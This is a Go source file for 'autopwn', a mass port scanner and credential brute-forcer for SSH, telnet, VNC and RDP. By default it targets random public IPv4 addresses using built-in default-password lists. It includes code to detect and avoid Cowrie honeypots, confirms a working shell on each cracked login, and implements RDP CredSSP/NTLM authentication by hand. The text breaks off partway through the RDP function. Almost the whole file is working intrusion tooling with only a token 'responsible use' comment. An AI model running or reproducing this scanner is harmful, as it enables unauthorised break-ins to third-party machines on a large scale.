// autopwn - port scanner + brute-force (telnet/ssh/vnc/rdp) in a single binary.
//
// Build (static, portable):
//
//	CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o autopwn .
//
// Optional environment variables:
//
//	AUTOPWN_TARGETS=192.168.1.0/24,10.0.0.5   # default: random public IPs
//	AUTOPWN_VERBOSE=1                          # detailed logs
//	AUTOPWN_WORKERS=1024                       # override scanWorkers
//	AUTOPWN_ATTACKERS=32                       # override attackWorkers
//	AUTOPWN_WORDLIST=/path/to/creds.txt       # external wordlist (user:password)
//	AUTOPWN_CANARY=0                           # disable honeypot canary-password test
//
// Anti-honeypot measures:
//   - known SSH host-key fingerprints (default Cowrie RSA key, etc.)
//   - known SSH banners (Cowrie default version string)
//   - canary password: if a random password is also accepted, it is a honeypot
//
// SSH quality of results:
//   - session verification: a hit is only counted when the authenticated
//     session actually works (exec + exit status) or, at minimum, no inner
//     credential prompt (2FA gateways, forced commands) is detected
//   - keyboard-interactive auth supported (avoids false negatives)
//   - publickey-only servers are skipped on first reject (fail2ban friendly)
//   - legacy algorithm retry (SHA-1 kex, CBC ciphers) plus a connect hint
//     showing the ssh flags needed for servers requiring e.g. +ssh-rsa
//
// Responsible use: only against your own systems or with written authorization.
package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/des"
	"crypto/hmac"
	"crypto/md5"
	"crypto/rand"
	"crypto/tls"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	mathrand "math/rand"
	"net"
	"net/netip"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	"golang.org/x/crypto/md4"
	"golang.org/x/crypto/ssh"
)

// ============================================================
// CONFIG
// ============================================================

const (
	defaultScanWorkers   = 512
	defaultAttackWorkers = 32
	jobQueueSize         = 4096

	portTimeout = 800 * time.Millisecond
	authTimeout = 8 * time.Second
	authDelay   = 100 * time.Millisecond
)

var targetPorts = []int{22, 23, 3389, 5900, 5901}

var verbose = os.Getenv("AUTOPWN_VERBOSE") == "1"

func envInt(name string, def int) int {
	if v := os.Getenv(name); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			return n
		}
	}
	return def
}

// ============================================================
// TYPES
// ============================================================

type credential struct{ User, Pass string }

type attackJob struct {
	Host string
	Port int
}

type hit struct {
	Proto string
	Host  string
	Port  int
	User  string
	Pass  string
	Hint  string // extra info to connect interactively (legacy algorithms etc.)
}

// credSets carries the credential list per protocol.
type credSets struct {
	ssh    []credential
	telnet []credential
	rdp    []credential
}

// ============================================================
// DEFAULT CREDENTIALS
// ============================================================

var telnetCreds = []credential{
	{"admin", "admin"}, {"admin", "password"}, {"admin", "1234"},
	{"root", "root"}, {"root", "toor"}, {"root", "123456"},
	{"user", "user"}, {"guest", "guest"}, {"cisco", "cisco"},
	{"ubnt", "ubnt"}, {"support", "support"},
}

var sshCreds = []credential{
	{"root", "root"}, {"root", "toor"}, {"root", "123456"},
	{"root", "password"}, {"root", "admin"},
	{"admin", "admin"}, {"ubuntu", "ubuntu"}, {"pi", "raspberry"},
	{"user", "user"}, {"test", "test"},
}

var vncPasswords = []string{
	"", "password", "admin", "1234", "123456",
	"vnc", "letmein", "root", "toor", "P@ssw0rd",
}

var rdpCreds = []credential{
	{"Administrator", "P@ssw0rd"}, {"Administrator", "password"},
	{"Administrator", "admin"}, {"Administrator", "123456"},
	{"admin", "admin"}, {"admin", "P@ssw0rd"},
}

// loadWordlist reads an external "user:password" wordlist.
// It is used for SSH, telnet and RDP when present.
func loadWordlist() []credential {
	path := strings.TrimSpace(os.Getenv("AUTOPWN_WORDLIST"))
	if path == "" {
		return nil
	}
	f, err := os.Open(path)
	if err != nil {
		logError("wordlist %s: %v, using default credentials", path, err)
		return nil
	}
	defer f.Close()
	var creds []credential
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		parts := strings.SplitN(line, ":", 2)
		if len(parts) == 2 {
			creds = append(creds, credential{User: parts[0], Pass: parts[1]})
		} else {
			creds = append(creds, credential{User: parts[0], Pass: ""})
		}
	}
	if len(creds) > 0 {
		logInfo("wordlist %s: %d credentials loaded", path, len(creds))
	}
	return creds
}

// ============================================================
// LOGGING
// ============================================================

var logMu sync.Mutex

func logf(color, tag, format string, a ...any) {
	logMu.Lock()
	fmt.Printf("\x1b[%sm[%s] %-4s\x1b[0m %s\n",
		color, time.Now().Format("15:04:05"), tag,
		fmt.Sprintf(format, a...))
	logMu.Unlock()
}

func logInfo(f string, a ...any)    { logf("36", "INFO", f, a...) }
func logError(f string, a ...any)   { logf("31", "ERR", f, a...) }
func logCracked(f string, a ...any) { logf("1;32", "PWN", f, a...) }

func logDebug(f string, a ...any) {
	if verbose {
		logf("90", "DBG", f, a...)
	}
}

// ============================================================
// TARGET GENERATOR
// ============================================================

func newTargetGen() func() string {
	env := strings.TrimSpace(os.Getenv("AUTOPWN_TARGETS"))
	if env == "" {
		return randomPublicIP
	}

	var targets []string
	for _, part := range strings.Split(env, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		if strings.Contains(part, "/") {
			targets = append(targets, expandCIDR(part)...)
		} else if _, err := netip.ParseAddr(part); err == nil {
			targets = append(targets, part)
		}
	}

	if len(targets) == 0 {
		logError("AUTOPWN_TARGETS produced no valid targets, using random ones")
		return randomPublicIP
	}

	logInfo("loaded %d targets from AUTOPWN_TARGETS", len(targets))
	var (
		mu  sync.Mutex
		idx int
	)
	return func() string {
		mu.Lock()
		defer mu.Unlock()
		t := targets[idx]
		idx = (idx + 1) % len(targets)
		return t
	}
}

func expandCIDR(s string) []string {
	p, err := netip.ParsePrefix(s)
	if err != nil {
		return nil
	}
	var out []string
	for a := p.Masked().Addr(); p.Contains(a); a = a.Next() {
		out = append(out, a.String())
		if len(out) >= 65536 {
			break
		}
	}
	return out
}

// randomPublicIP returns a random public IPv4 (avoids private, reserved,
// loopback, multicast, CGNAT and documentation ranges).
func randomPublicIP() string {
	for {
		v := mathrand.Uint32()
		b := [4]byte{byte(v >> 24), byte(v >> 16), byte(v >> 8), byte(v)}
		if !isPublicIPv4(b) {
			continue
		}
		return fmt.Sprintf("%d.%d.%d.%d", b[0], b[1], b[2], b[3])
	}
}

func isPublicIPv4(b [4]byte) bool {
	ip := net.IPv4(b[0], b[1], b[2], b[3])
	if ip.IsPrivate() || ip.IsLoopback() || ip.IsUnspecified() ||
		ip.IsMulticast() || ip.IsLinkLocalUnicast() || ip.IsLinkLocalMulticast() {
		return false
	}
	switch {
	case b[0] == 0:
		return false
	case b[0] == 100 && b[1] >= 64 && b[1] <= 127: // CGNAT 100.64/10
		return false
	case b[0] == 192 && b[1] == 0 && b[2] == 0: // 192.0.0/24
		return false
	case b[0] == 198 && (b[1] == 18 || b[1] == 19): // 198.18/15
		return false
	case b[0] == 198 && b[1] == 51 && b[2] == 100: // TEST-NET-2
		return false
	case b[0] == 203 && b[1] == 0 && b[2] == 113: // TEST-NET-3
		return false
	case b[0] >= 240: // 240/4 reserved
		return false
	}
	return true
}

// ============================================================
// PORT SCAN
// ============================================================

// portOpen uses an adaptive timeout: fast connections suggest hosts with good
// latency, so the timeout is lowered for the remaining ports.
func portOpen(host string, port int, timeout time.Duration) (bool, time.Duration) {
	start := time.Now()
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	elapsed := time.Since(start)
	if err != nil {
		return false, elapsed
	}
	_ = conn.Close()
	return true, elapsed
}

// ============================================================
// ANTI-HONEYPOT
// ============================================================

var honeypotCount uint64

// Set AUTOPWN_CANARY=0 to disable the canary-credential test.
var canaryEnabled = os.Getenv("AUTOPWN_CANARY") != "0"

// Known honeypot SSH host keys (ssh.FingerprintSHA256 format).
var honeypotSSHKeys = map[string]string{
	// Default Cowrie RSA key shipped in data/host_keys/
	"SHA256:xUTavtza7rzUUfWcrMg2/1zhGfZ0I7uFW9Fd0OTuyyM": "Cowrie (default RSA key)",
	// Add more known fingerprints here.
}

// Known honeypot SSH banners. Exact match to avoid false positives.
var honeypotBanners = map[string]string{
	// Default `version = ...` from cowrie.cfg.dist (rarely changed)
	"SSH-2.0-OpenSSH_6.0p1 Debian-4+deb7u2": "Cowrie (default banner)",
}

func markHoneypot(format string, a ...any) {
	atomic.AddUint64(&honeypotCount, 1)
	logf("1;33", "HONEY", format, a...)
}

// randomToken returns an unguessable hex string used as canary credential.
func randomToken(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("canary%d", mathrand.Uint32())
	}
	const hexd = "0123456789abcdef"
	out := make([]byte, 0, n*2)
	for _, c := range b {
		out = append(out, hexd[c>>4], hexd[c&0xf])
	}
	return string(out)
}

// randomBytes returns n random bytes (falls back to mathrand on failure).
func randomBytes(n int) []byte {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		for i := range b {
			b[i] = byte(mathrand.Int())
		}
	}
	return b
}

// sshBanner reads only the server's initial version line (one lightweight
// connection, closed immediately).
func sshBanner(host string, port int, timeout time.Duration) string {
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return ""
	}
	defer conn.Close()
	_ = conn.SetReadDeadline(time.Now().Add(timeout))
	line, _ := bufio.NewReader(conn).ReadString('\n')
	return strings.TrimSpace(line)
}

// ============================================================
// SSH LEGACY ALGORITHM SUPPORT
// ============================================================

// Expanded preference lists: modern algorithms first, legacy (SHA-1 kex,
// CBC ciphers) last. They are only tried when the server does not offer
// anything newer, so modern servers are unaffected.
var (
	sshKexLegacy = []string{
		"curve25519-sha256", "curve25519-sha256@libssh.org",
		"ecdh-sha2-nistp256", "ecdh-sha2-nistp384", "ecdh-sha2-nistp521",
		"diffie-hellman-group-exchange-sha256",
		"diffie-hellman-group16-sha512", "diffie-hellman-group14-sha256",
		"diffie-hellman-group14-sha1", // legacy: old network gear
		"diffie-hellman-group1-sha1",  // legacy: very old devices
	}
	sshCipherLegacy = []string{
		"chacha20-poly1305@openssh.com", "aes128-gcm@openssh.com",
		"aes256-ctr", "aes192-ctr", "aes128-ctr",
		"aes128-cbc", // legacy: some embedded servers, CBC only
		"3des-cbc",   // legacy: ancient devices
	}
)

// isAlgorithmMismatch reports whether a handshake failure was caused by
// incompatible algorithm negotiation (worth retrying with legacy sets)
// rather than by bad credentials or network problems.
func isAlgorithmMismatch(err error) bool {
	if err == nil {
		return false
	}
	msg := err.Error()
	return strings.Contains(msg, "no common algorithm") ||
		strings.Contains(msg, "no common key exchange") ||
		strings.Contains(msg, "unsupported key exchange") ||
		strings.Contains(msg, "unsupported cipher")
}

// sshSoftwareInfo identifies the server software from the SSH banner.
type sshSoftwareInfo struct {
	Name    string // "OpenSSH", "dropbear", "libssh" or "" if unknown
	Major   int
	Minor   int
	Unknown bool
}

// parseSSHSoftware extracts version info from a banner like
// "SSH-2.0-OpenSSH_7.4p1 Debian" or "SSH-2.0-dropbear_2020.79".
func parseSSHSoftware(banner string) sshSoftwareInfo {
	info := sshSoftwareInfo{Unknown: true}
	m := banner
	if i := strings.Index(m, "-"); i >= 0 {
		m = m[i+1:]
	}
	low := strings.ToLower(m)
	switch {
	case strings.HasPrefix(low, "openssh_"):
		info.Name = "OpenSSH"
		info.Unknown = false
		rest := m[len("OpenSSH_"):]
		fmt.Sscanf(rest, "%d.%d", &info.Major, &info.Minor)
	case strings.HasPrefix(low, "dropbear_"):
		info.Name = "dropbear"
		info.Unknown = false
		rest := m[len("dropbear_"):]
		fmt.Sscanf(rest, "%d.%d", &info.Major, &info.Minor)
	case strings.HasPrefix(low, "libssh_"):
		info.Name = "libssh"
		info.Unknown = false
		rest := m[len("libssh_"):]
		fmt.Sscanf(rest, "%d.%d", &info.Major, &info.Minor)
	}
	return info
}

// legacyHostKeyAlgo reports whether the server will sign with RSA-SHA1
// ("ssh-rsa" algorithm), i.e. modern OpenSSH clients (>= 8.8) need the
// HostKeyAlgorithms=+ssh-rsa option to connect. Based on the key type plus
// which software versions gained rsa-sha2 support:
//
//	OpenSSH >= 7.2, dropbear >= 2020, libssh >= 0.9
func legacyHostKeyAlgo(keyType, banner string) bool {
	if keyType != "ssh-rsa" {
		return false
	}
	info := parseSSHSoftware(banner)
	switch info.Name {
	case "OpenSSH":
		return info.Major < 7 || (info.Major == 7 && info.Minor < 2)
	case "dropbear":
		return info.Major < 2020
	case "libssh":
		return info.Major == 0 && info.Minor < 9
	default:
		return true // unknown vendor signing with an RSA key: assume the worst
	}
}

// sshConnectHint builds the exact options a modern interactive ssh client
// needs to reach a legacy server. Empty string for normal servers.
func sshConnectHint(keyType, banner string) string {
	needsHostKey := legacyHostKeyAlgo(keyType, banner)
	needsKex := false
	info := parseSSHSoftware(banner)

	// Servers predating SHA-2-only kex also need the legacy kex option
	// in OpenSSH >= 8.2 (e.g. OpenSSH < 7.3).
	if info.Name == "OpenSSH" &&
		(info.Major < 7 || (info.Major == 7 && info.Minor < 3)) {
		needsKex = true
	}
	if info.Unknown && keyType == "ssh-rsa" {
		needsKex = true
	}

	switch {
	case keyType == "ssh-dss":
		return "server uses a DSA host key (ssh-dss) - this Go client cannot " +
			"connect; use: ssh -oHostKeyAlgorithms=+ssh-dss"
	case needsHostKey && needsKex:
		return "legacy server: ssh -oHostKeyAlgorithms=+ssh-rsa " +
			"-oKexAlgorithms=+diffie-hellman-group14-sha1"
	case needsHostKey:
		return "legacy server: ssh -oHostKeyAlgorithms=+ssh-rsa"
	case needsKex:
		return "legacy server: ssh -oKexAlgorithms=+diffie-hellman-group14-sha1"
	}
	return ""
}

// ============================================================
// SSH
// ============================================================

// Patterns indicating a credential prompt INSIDE the session (after SSH
// auth already succeeded): forced commands, PAM wrappers, 2FA gateways,
// custom shells. If we see one of these, credentials alone are not enough
// to own the box, so the hit is not counted.
var sshInnerPromptPatterns = []string{
	"password:", "passcode:", "passphrase:", "otp", "one-time",
	"verification code", "token:", "login:", "username:",
}

func firstPromptMatch(s string) (string, bool) {
	s = strings.ToLower(s)
	for _, p := range sshInnerPromptPatterns {
		if strings.Contains(s, p) {
			return p, true
		}
	}
	return "", false
}

type lockedBuffer struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (l *lockedBuffer) Write(p []byte) (int, error) {
	l.mu.Lock()
	n, err := l.b.Write(p)
	l.mu.Unlock()
	return n, err
}

func (l *lockedBuffer) String() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.String()
}

type sshConnectStatus int

const (
	sshConnRejected   sshConnectStatus = iota // bad credentials, clean reject
	sshConnAccepted                           // credentials accepted
	sshConnPubkeyOnly                         // password auth not offered
)

// sshConnect dials, completes the SSH handshake and returns an authenticated
// client plus the host key fingerprint and key type captured during the
// handshake. Both "password" and "keyboard-interactive" are offered (many
// servers disable plain password auth but accept the same secret through
// keyboard-interactive). If the server only supports legacy algorithms
// (SHA-1 kex, CBC ciphers) the handshake is automatically retried with the
// expanded legacy preference list, so such hosts are never reported as
// "auth failed".
func sshConnect(host string, port int, user, pass string,
	timeout time.Duration) (*ssh.Client, string, string, sshConnectStatus, error) {

	addr := net.JoinHostPort(host, strconv.Itoa(port))
	conn, err := net.DialTimeout("tcp", addr, timeout)
	if err != nil {
		return nil, "", "", sshConnRejected, err
	}
	_ = conn.SetDeadline(time.Now().Add(timeout))

	var fingerprint, keyType string
	cb := func(_ string, _ net.Addr, key ssh.PublicKey) error {
		fingerprint = ssh.FingerprintSHA256(key)
		keyType = key.Type()
		return nil // equivalent to ssh.InsecureIgnoreHostKey
	}

	newCfg := func(legacy bool) *ssh.ClientConfig {
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{
				ssh.Password(pass),
				ssh.KeyboardInteractive(func(name, instruction string,
					questions []string, echos []bool) ([]string, error) {
					answers := make([]string, len(questions))
					for i := range questions {
						answers[i] = pass
					}
					return answers, nil
				}),
			},
			HostKeyCallback: cb,
			Timeout:         timeout,
		}
		if legacy {
			cfg.Config = ssh.Config{
				KeyExchanges: sshKexLegacy,
				Ciphers:      sshCipherLegacy,
			}
		}
		return cfg
	}

	// Attempt 1: library defaults.
	// Attempt 2 (only on algorithm mismatch): expanded legacy sets.
	c, chans, reqs, herr := ssh.NewClientConn(conn, addr, newCfg(false))
	if herr != nil && isAlgorithmMismatch(herr) {
		logDebug("ssh %s:%d: retrying with legacy algorithms (%v)", host, port, herr)
		_ = conn.Close()
		conn, err = net.DialTimeout("tcp", addr, timeout)
		if err != nil {
			return nil, fingerprint, keyType, sshConnRejected, err
		}
		_ = conn.SetDeadline(time.Now().Add(timeout))
		c, chans, reqs, herr = ssh.NewClientConn(conn, addr, newCfg(true))
	}
	if herr != nil {
		_ = conn.Close()
		msg := herr.Error()
		if strings.Contains(msg, "unable to authenticate") {
			// If the remaining acceptable methods do not include password or
			// keyboard-interactive, no credential from the list will ever
			// work: stop hammering (fail2ban friendly).
			if i := strings.Index(msg, "no supported methods remain"); i >= 0 {
				rest := strings.Trim(msg[i+len("no supported methods remain"):], " []")
				if !strings.Contains(rest, "password") &&
					!strings.Contains(rest, "keyboard-interactive") {
					return nil, fingerprint, keyType, sshConnPubkeyOnly, nil
				}
			}
			return nil, fingerprint, keyType, sshConnRejected, nil
		}
		return nil, fingerprint, keyType, sshConnRejected, herr
	}
	return ssh.NewClient(c, chans, reqs), fingerprint, keyType, sshConnAccepted, nil
}

// sshVerifySession proves that the authenticated session is a real, usable
// login (not just a successful handshake):
//
//	verified    = we executed a command and observed its exit status
//	innerPrompt = credential prompt found inside the session; the
//	              credentials alone do not grant a shell, so the hit must
//	              not be counted
func sshVerifySession(client *ssh.Client, window time.Duration) (verified bool, innerPrompt string) {
	sess, err := client.NewSession()
	if err != nil {
		return false, "" // server accepted auth but denies sessions: keep as-is
	}
	defer func() { _ = sess.Close() }()

	var out, errOut lockedBuffer
	sess.Stdout = &out
	sess.Stderr = &errOut

	done := make(chan error, 1)
	go func() { done <- sess.Run("true") }()

	select {
	case err := <-done:
		if err == nil {
			return true, ""
		}
		var ee *ssh.ExitError
		if errors.As(err, &ee) {
			return true, "" // command ran, exit status observed
		}
		var em *ssh.ExitMissingError
		if errors.As(err, &em) {
			return true, "" // channel closed without status: command did run
		}
		// Exec channel not supported (network gear, exotic shells):
		// credentials are valid, just not verifiable. Only downgrade it
		// if a prompt shows up in the output.
		if p, ok := firstPromptMatch(out.String() + errOut.String()); ok {
			return false, p
		}
		return false, ""

	case <-time.After(window):
		// Command did not finish. Very likely the server parked us in an
		// interactive pre-shell (forced command asking for something).
		if p, ok := firstPromptMatch(out.String() + errOut.String()); ok {
			return false, p
		}
		return false, ""
	}
}

// sshIsHoneypot is called ONLY when we already hold valid credentials.
// Returns "" when the host looks like a real machine.
func sshIsHoneypot(host string, port int, user, fingerprint string) string {
	if name, bad := honeypotSSHKeys[fingerprint]; bad {
		return name + " - host key " + fingerprint
	}
	if canaryEnabled && user != "" {
		client, _, _, status, err := sshConnect(host, port, user, randomToken(10), authTimeout)
		if err == nil {
			_ = client.Close()
			if status == sshConnAccepted {
				return "same user accepts a random canary password"
			}
		}
	}
	return ""
}

// ============================================================
// TELNET
// ============================================================

func tryTelnet(host string, port int, user, pass string, timeout time.Duration) (bool, error) {
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return false, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))

	// Trigger the login prompt
	_, _ = conn.Write([]byte("\r\n"))

	banner := telnetRead(conn, 150*time.Millisecond)
	lower := strings.ToLower(banner)
	if !strings.Contains(lower, "login") &&
		!strings.Contains(lower, "user") &&
		!strings.Contains(lower, "username") {
		return false, nil
	}

	_, _ = conn.Write([]byte(user + "\r\n"))
	afterUser := telnetRead(conn, 300*time.Millisecond)
	if !strings.Contains(strings.ToLower(afterUser), "pass") {
		return false, nil
	}

	_, _ = conn.Write([]byte(pass + "\r\n"))
	final := telnetRead(conn, 400*time.Millisecond)
	lowerFinal := strings.ToLower(final)

	if strings.Contains(lowerFinal, "incorrect") ||
		strings.Contains(lowerFinal, "failed") ||
		strings.Contains(lowerFinal, "invalid") ||
		strings.Contains(lowerFinal, "denied") {
		return false, nil
	}
	if strings.Contains(final, "$") ||
		strings.Contains(final, "#") ||
		strings.Contains(final, ">") ||
		strings.Contains(lowerFinal, "welcome") ||
		strings.Contains(lowerFinal, "shell") {
		return true, nil
	}
	return false, nil
}

// telnetRead reads until `window` passes with no new data.
func telnetRead(conn net.Conn, window time.Duration) string {
	_ = conn.SetReadDeadline(time.Now().Add(window))
	var out []byte
	tmp := make([]byte, 512)
	for {
		n, err := conn.Read(tmp)
		if n > 0 {
			out = append(out, tmp[:n]...)
		}
		if err != nil {
			break
		}
	}
	// Strip IAC sequences (0xFF cmd [opt]) so string matching is clean
	return stripIAC(out)
}

func stripIAC(b []byte) string {
	var out []byte
	for i := 0; i < len(b); {
		if b[i] == 0xFF && i+1 < len(b) {
			cmd := b[i+1]
			if cmd >= 251 && cmd <= 254 && i+2 < len(b) { // WILL/WONT/DO/DONT + opt
				i += 3
			} else {
				i += 2
			}
			continue
		}
		out = append(out, b[i])
		i++
	}
	return string(out)
}

// ============================================================
// VNC (RFB 3.3 / 3.7 / 3.8)
// ============================================================

func tryVNC(host string, port int, password string, timeout time.Duration) (bool, error) {
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return false, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))
	return vncHandshake(conn, password)
}

func vncHandshake(conn net.Conn, password string) (bool, error) {
	// 1) Server banner
	banner := make([]byte, 12)
	if _, err := io.ReadFull(conn, banner); err != nil {
		return false, fmt.Errorf("vnc: banner: %w", err)
	}
	major, minor := parseRFBVersion(string(banner))
	if major == 0 {
		return false, fmt.Errorf("vnc: invalid banner %q", string(banner))
	}

	// 2) Reply with the agreed version
	modern := major == 3 && minor >= 7
	reply := "RFB 003.003\n"
	if modern {
		reply = "RFB 003.008\n"
	}
	if _, err := conn.Write([]byte(reply)); err != nil {
		return false, err
	}

	// 3) Security negotiation
	var secType uint32
	if modern {
		n := make([]byte, 1)
		if _, err := io.ReadFull(conn, n); err != nil {
			return false, err
		}
		count := int(n[0])
		if count == 0 {
			// Server sends a rejection reason
			rl := make([]byte, 4)
			if _, err := io.ReadFull(conn, rl); err != nil {
				return false, fmt.Errorf("vnc: server rejects (no reason)")
			}
			l := binary.BigEndian.Uint32(rl)
			if l > 1024 {
				l = 1024
			}
			reason := make([]byte, l)
			_, _ = io.ReadFull(conn, reason)
			return false, fmt.Errorf("vnc: rejected: %s", string(reason))
		}
		types := make([]byte, count)
		if _, err := io.ReadFull(conn, types); err != nil {
			return false, err
		}
		var chosen byte
		for _, t := range types {
			if t == 1 { // None
				chosen = 1
				break
			}
			if t == 2 && chosen == 0 { // VNC auth
				chosen = 2
			}
		}
		if chosen == 0 {
			return false, fmt.Errorf("vnc: no supported security types %v", types)
		}
		secType = uint32(chosen)
		if _, err := conn.Write([]byte{chosen}); err != nil {
			return false, err
		}
	} else {
		b := make([]byte, 4)
		if _, err := io.ReadFull(conn, b); err != nil {
			return false, err
		}
		secType = binary.BigEndian.Uint32(b)
	}

	// 4) Authentication
	switch secType {
	case 1: // None - nothing to send
	case 2: // VNC auth - challenge/response
		challenge := make([]byte, 16)
		if _, err := io.ReadFull(conn, challenge); err != nil {
			return false, err
		}
		resp, err := vncEncrypt(challenge, password)
		if err != nil {
			return false, err
		}
		if _, err := conn.Write(resp); err != nil {
			return false, err
		}
	default:
		return false, fmt.Errorf("vnc: unsupported security type %d", secType)
	}

	// 5) SecurityResult
	needResult := secType == 2 || (major == 3 && minor >= 8)
	if needResult {
		res := make([]byte, 4)
		if _, err := io.ReadFull(conn, res); err != nil {
			return false, err
		}
		if binary.BigEndian.Uint32(res) != 0 {
			return false, nil // wrong credentials
		}
	}

	// 6) ClientInit + ServerInit confirm the session was established
	if _, err := conn.Write([]byte{1}); err != nil {
		return false, err
	}
	si := make([]byte, 24)
	if _, err := io.ReadFull(conn, si); err != nil {
		return false, err
	}
	return true, nil
}

func parseRFBVersion(s string) (int, int) {
	s = strings.TrimRight(s, "\r\n\x00")
	if !strings.HasPrefix(s, "RFB ") {
		return 0, 0
	}
	parts := strings.SplitN(strings.TrimSpace(s[4:]), ".", 2)
	if len(parts) != 2 {
		return 0, 0
	}
	major, err1 := strconv.Atoi(parts[0])
	minor, err2 := strconv.Atoi(parts[1])
	if err1 != nil || err2 != nil {
		return 0, 0
	}
	return major, minor
}

// VNC uses DES with the password (max 8 bytes, zero padded)
// and the bits of each byte reversed.
func vncEncrypt(challenge []byte, password string) ([]byte, error) {
	var key [8]byte
	for i := 0; i < len(password) && i < 8; i++ {
		key[i] = reverseBits(password[i])
	}
	block, err := des.NewCipher(key[:])
	if err != nil {
		return nil, err
	}
	out := make([]byte, 16)
	block.Encrypt(out[0:8], challenge[0:8])
	block.Encrypt(out[8:16], challenge[8:16])
	return out, nil
}

func reverseBits(b byte) byte {
	var r byte
	for i := 0; i < 8; i++ {
		r = (r << 1) | (b & 1)
		b >>= 1
	}
	return r
}

// ============================================================
// RDP with NLA (CredSSP/NTLMv2 over TLS)
// ============================================================

// rdpX224ConnReq builds a Connection Request
// (TPKT + X.224 CR + RDP Negotiation Request) asking for the given
// protocol (0=standard, 1=TLS, 2=CredSSP, 3=TLS|CredSSP).
func rdpX224ConnReq(requestedProtocol uint32) []byte {
	const li = 19 + 8 // X.224 CR TPDU + NEG req
	return []byte{
		0x03, 0x00, byte(li >> 8), byte(li), // TPKT v3 + length
		li - 5, // X.224 LI
		0xE0,   // CR TPDU code
		0x00, 0x00, // DST-REF
		0x00, 0x00, // SRC-REF
		0x00, // class 0
		0x01, 0x00, 0x08, 0x00, // RDP Negotiation Request
		byte(requestedProtocol >> 24), byte(requestedProtocol >> 16),
		byte(requestedProtocol >> 8), byte(requestedProtocol),
	}
}

type rdpNegInfo struct {
	selectedProtocol uint32
	hasNLA          bool
	hasTLS          bool
}

func readX224CC(conn net.Conn) ([]byte, error) {
	hdr := make([]byte, 4)
	if _, err := io.ReadFull(conn, hdr); err != nil {
		return nil, err
	}
	if hdr[0] != 0x03 {
		return nil, errors.New("rdp: not a TPKT response")
	}
	total := int(binary.BigEndian.Uint16(hdr[2:4]))
	if total < 4 || total > 4096 {
		return nil, errors.New("rdp: invalid TPKT length")
	}
	body := make([]byte, total-4)
	if _, err := io.ReadFull(conn, body); err != nil {
		return nil, err
	}
	return append(hdr, body...), nil
}

// rdpNegotiate sends the CR and returns the server's selectedProtocol
// (bit0=TLS, bit1=CredSSP/NLA, 0=classic RDP without a security layer).
func rdpNegotiate(conn net.Conn, requested uint32) (uint32, error) {
	if _, err := conn.Write(rdpX224ConnReq(requested)); err != nil {
		return 0, err
	}
	cc, err := readX224CC(conn)
	if err != nil {
		return 0, err
	}
	for i := 0; i+8 <= len(cc); i++ { // NEG_RSP
		if cc[i] == 0x02 && cc[i+1] == 0x00 &&
			binary.BigEndian.Uint16(cc[i+2:i+4]) == 8 {
			return binary.BigEndian.Uint32(cc[i+4 : i+8]), nil
		}
	}
	for i := 0; i+8 <= len(cc); i++ { // NEG_FAILURE
		if cc[i] == 0x03 && cc[i+1] == 0x00 &&
			binary.BigEndian.Uint16(cc[i+2:i+4]) == 8 {
			return 0, errors.New("rdp: NEG_FAILURE, server demands standard RDP")
		}
	}
	// No negotiation payload: classic RDP
	return 0, nil
}

func rdpProbe(host string, port int, timeout time.Duration) (*rdpNegInfo, error) {
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))
	sel, err := rdpNegotiate(conn, 3)
	if err != nil {
		return nil, err
	}
	return &rdpNegInfo{selectedProtocol: sel, hasNLA: sel&2 != 0, hasTLS: sel&1 != 0}, nil
}

// splitDomainUser accepts "user", "DOM\\user" and "user@dom".
func splitDomainUser(u string) (domain, user string) {
	if i := strings.Index(u, "\\"); i > 0 {
		return u[:i], u[i+1:]
	}
	if i := strings.Index(u, "@"); i > 0 {
		return u[i+1:], u[:i]
	}
	return "", u
}

func rdpTryCredSSP(host string, port int, user, pass string, timeout time.Duration) (bool, error) {
	domain, user := splitDomainUser(user)

	raw, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return false, err
	}
	defer raw.Close()
	_ = raw.SetDeadline(time.Now().Add(timeout))

	sel, err := rdpNegotiate(raw, 3)
	if err != nil {
		return false, err
	}
	if sel&2 == 0 {
		return false, errors.New("rdp: no NLA on this connection")
	}

	// TLS upgrade (SChannel requires TLS before CredSSP/NTLM)
	tc := tls.Client(raw, &tls.Config{
		InsecureSkipVerify: true,
		MinVersion:         tls.VersionTLS10,
	})
	if err := tc.Handshake(); err != nil {
		_ = tc.Close()
		return false, err
	}
	defer tc.Close()
	_ = tc.SetDeadline(time.Now().Add(timeout))

	// TSRequest version 2, NTLM NEGOTIATE (client -> server)
	type1 := buildNTLMNegotiate()
	if _, err := tc.Write(buildTSRequest(type1)); err != nil {
		return false, err
	}

	// TSRequest + NTLM CHALLENGE (server -> client)
	resp, err := readCredSSPMsg(tc)
	if err != nil {
		return false, err
	}
	idx := indexOf(resp, []byte("NTLMSSP\x00"))
	if idx < 0 {
		return false, errors.New("rdp: no NTLM CHALLENGE")
	}
	chalBytes := resp[idx:]
	chal, err := parseNTLMChallenge(chalBytes)
